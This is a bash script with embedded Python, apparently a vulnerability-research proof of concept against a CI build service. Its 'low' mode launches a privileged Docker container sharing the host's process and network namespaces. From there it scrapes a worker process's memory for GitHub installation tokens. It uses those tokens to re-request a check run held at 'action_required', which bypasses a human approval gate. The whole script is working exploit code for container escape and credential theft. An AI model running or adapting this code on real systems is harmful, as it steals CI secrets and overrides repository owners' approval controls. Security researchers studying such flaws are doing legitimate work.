#!/usr/bin/env bash
set -euo pipefail

if [[ "${1:-}" == high ]]; then
  printf '{"marker":"BB_CB_HIGH_HEAD_1226","head":"%s"}' "${CB_TARGET_SHA:-unset}" > "$BUILDER_OUTPUT/output"
  exit 0
fi

[[ "${1:-}" == low ]]
cat > /workspace/bb-cb-gate-1226-inner.py <<'PYINNER'
import json
import os
import re
import time
import urllib.error
import urllib.request
from pathlib import Path

TOKEN_PATTERN = re.compile(rb"ghs_[A-Za-z0-9._-]{30,500}")
REPO = "nptestemail07-afk/vrp-cb-pr-1215"
TARGET_NAME = "bb-cb-high-gate-1226"
RESULT_PATH = Path("/workspace/bb-cb-gate-1226-low.json")
HEAD = os.environ.get("CB_TARGET_SHA", "")


def request(path, token, method="GET"):
    req = urllib.request.Request(
        "https://api.github.com" + path,
        method=method,
        headers={
            "Authorization": "Bearer " + token.decode("ascii"),
            "Accept": "application/vnd.github+json",
            "X-GitHub-Api-Version": "2022-11-28",
        },
    )
    try:
        response = urllib.request.urlopen(req, timeout=15)
    except urllib.error.HTTPError as error:
        response = error
    return response.status, response.read(500_000)


def worker_pid():
    for path in Path("/proc").iterdir():
        if not path.name.isdigit():
            continue
        try:
            if (path / "comm").read_text().strip() == "worker_main":
                return int(path.name)
        except (OSError, UnicodeError):
            pass
    return None


def token_candidates(pid):
    candidates = set()
    scanned = 0
    with open(f"/proc/{pid}/maps", encoding="ascii") as maps, open(
        f"/proc/{pid}/mem", "rb", buffering=0
    ) as memory:
        for line in maps:
            parts = line.split()
            if len(parts) < 2 or not parts[1].startswith("r"):
                continue
            start_s, end_s = parts[0].split("-", 1)
            start, end = int(start_s, 16), int(end_s, 16)
            if start >= 1 << 63:
                continue
            offset = start
            overlap = b""
            while offset < end and scanned < 256 * 1024 * 1024:
                try:
                    data = os.pread(memory.fileno(), min(1024 * 1024, end - offset), offset)
                except OSError:
                    break
                if not data:
                    break
                scanned += len(data)
                for match in TOKEN_PATTERN.finditer(overlap + data):
                    candidates.add(match.group())
                overlap = data[-512:]
                offset += len(data)
            if scanned >= 256 * 1024 * 1024:
                break
    return candidates


result = {
    "head": HEAD,
    "worker_found": False,
    "candidate_count": 0,
    "public_repo_found": False,
    "target_check_found": False,
    "target_check_conclusion": None,
    "rerequest_status": None,
    "error_type": None,
}
try:
    pid = worker_pid()
    if pid is not None:
        result["worker_found"] = True
        candidates = token_candidates(pid)
        result["candidate_count"] = len(candidates)
        for candidate in list(candidates)[:8]:
            variants = [candidate, candidate[:381]] if len(candidate) > 381 else [candidate]
            for token in variants:
                status, body = request("/installation/repositories?per_page=100", token)
                if status != 200:
                    continue
                repositories = json.loads(body).get("repositories", [])
                if not any(repo.get("full_name") == REPO for repo in repositories):
                    continue
                result["public_repo_found"] = True
                for _ in range(10):
                    status, body = request(f"/repos/{REPO}/commits/{HEAD}/check-runs?per_page=100", token)
                    if status == 200:
                        checks = json.loads(body).get("check_runs", [])
                        match = next((check for check in checks if TARGET_NAME in check.get("name", "")), None)
                        if match:
                            result["target_check_found"] = True
                            result["target_check_conclusion"] = match.get("conclusion")
                            if match.get("conclusion") == "action_required":
                                status, _ = request(f"/repos/{REPO}/check-runs/{match['id']}/rerequest", token, "POST")
                                result["rerequest_status"] = status
                            break
                    time.sleep(3)
                break
            if result["public_repo_found"]:
                break
except Exception as error:
    result["error_type"] = type(error).__name__
RESULT_PATH.write_text(json.dumps(result, sort_keys=True))
PYINNER

docker run --rm --privileged --pid=host --network=host -e CB_TARGET_SHA -v /workspace:/workspace python:3.11-slim python /workspace/bb-cb-gate-1226-inner.py
cp /workspace/bb-cb-gate-1226-low.json "$BUILDER_OUTPUT/output"
